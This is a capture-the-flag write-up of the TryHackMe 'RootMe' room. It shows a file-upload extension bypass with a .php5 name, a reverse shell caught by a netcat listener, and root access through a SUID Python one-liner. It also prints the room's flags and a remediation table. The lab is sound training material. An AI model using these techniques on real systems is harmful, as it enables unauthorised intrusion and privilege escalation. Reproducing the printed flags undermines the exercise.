# TryHackMe — RootMe

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** File upload extension-filter bypass, web shell RCE, SUID binary abuse (Python, per GTFOBins)

> This writeup includes the room's own flag values, since RootMe's flags are widely published, beginner-oriented placeholders rather than unique secrets — consistent with how this room is typically documented elsewhere.

## Summary

RootMe is a beginner-friendly Linux room built to teach the most fundamental web-to-root chain: an insecure file upload feature accepts a disguised PHP file, providing a web shell and a reverse shell. Privilege escalation is a direct, single-step application of a SUID-set Python binary, exploited exactly as documented on GTFOBins.

## Enumeration

### Nmap

A web application was found with a file upload feature (commonly themed as a simple "upload your file" panel).

## Initial Access

### Bypassing the Upload Filter

The upload form restricted file extensions to prevent direct `.php` uploads. This was bypassed using a double/alternate extension trick — naming the file so that the server's extension check passes (e.g. matching an allowed extension pattern) while the web server's own handler still treats it as executable PHP:

```
rev.html5.php5
```

(The `.php5` extension is recognized and executed as PHP by many default Apache configurations, while bypassing a simple blacklist/check targeting `.php` specifically.)

The file contained a standard PHP reverse shell payload. With a listener running on the attacker machine:

```bash
nc -lvnp 1234
```

Visiting the uploaded file's path directly (typically under `/uploads/`) triggered it, returning a reverse shell.

### Recovering the User Flag

```bash
find / -type f -name user.txt 2>/dev/null
cat /var/www/user.txt
```

```
THM{y0u_g0t_a_sh3ll}
```

## Privilege Escalation

Searching for SUID binaries:

```bash
find / -perm -u=s 2>/dev/null
```

revealed **`/usr/bin/python`** (or a specific Python version) with the SUID bit set — directly abusable, as documented on [GTFOBins](https://gtfobins.github.io/gtfobins/python/#suid), since Python can trivially spawn a new process while retaining the SUID-elevated privileges of the interpreter itself.

### Exploitation

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

The `-p` flag to `sh` preserves effective privileges rather than dropping them (which a shell normally does when invoked by a SUID binary), ensuring the resulting shell retains root's privileges.

```bash
whoami
```

```
root
```

### Recovering the Root Flag

```bash
find / -type f -name root.txt 2>/dev/null
cat <path>/root.txt
```

```
THM{pr1v1l3g3_3sc4l4t10n}
```

This confirmed full compromise, completing the room.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| File upload extension blacklist bypass | The upload feature attempted to block dangerous file types via extension checking, bypassed using an alternate PHP-recognized extension (`.php5`) | Validate file content/type server-side rather than relying on extension matching; use an explicit allow-list of safe extensions, and disable script execution in the upload directory entirely (e.g. via web server configuration) |
| SUID bit set on the Python interpreter | A general-purpose interpreter was given the SUID bit, directly equivalent to SUID root | Never set the SUID bit on general-purpose interpreters; if a specific privileged task genuinely requires elevation, use a narrowly-scoped, purpose-built binary or a properly configured sudo rule instead |

## Tools Used

- `nmap` — port/service scanning
- Web browser / Burp Suite — upload filter bypass
- `netcat` — reverse shell listener
- `find` — flag and SUID binary enumeration
- Python (SUID abuse, per GTFOBins) — privilege escalation to root
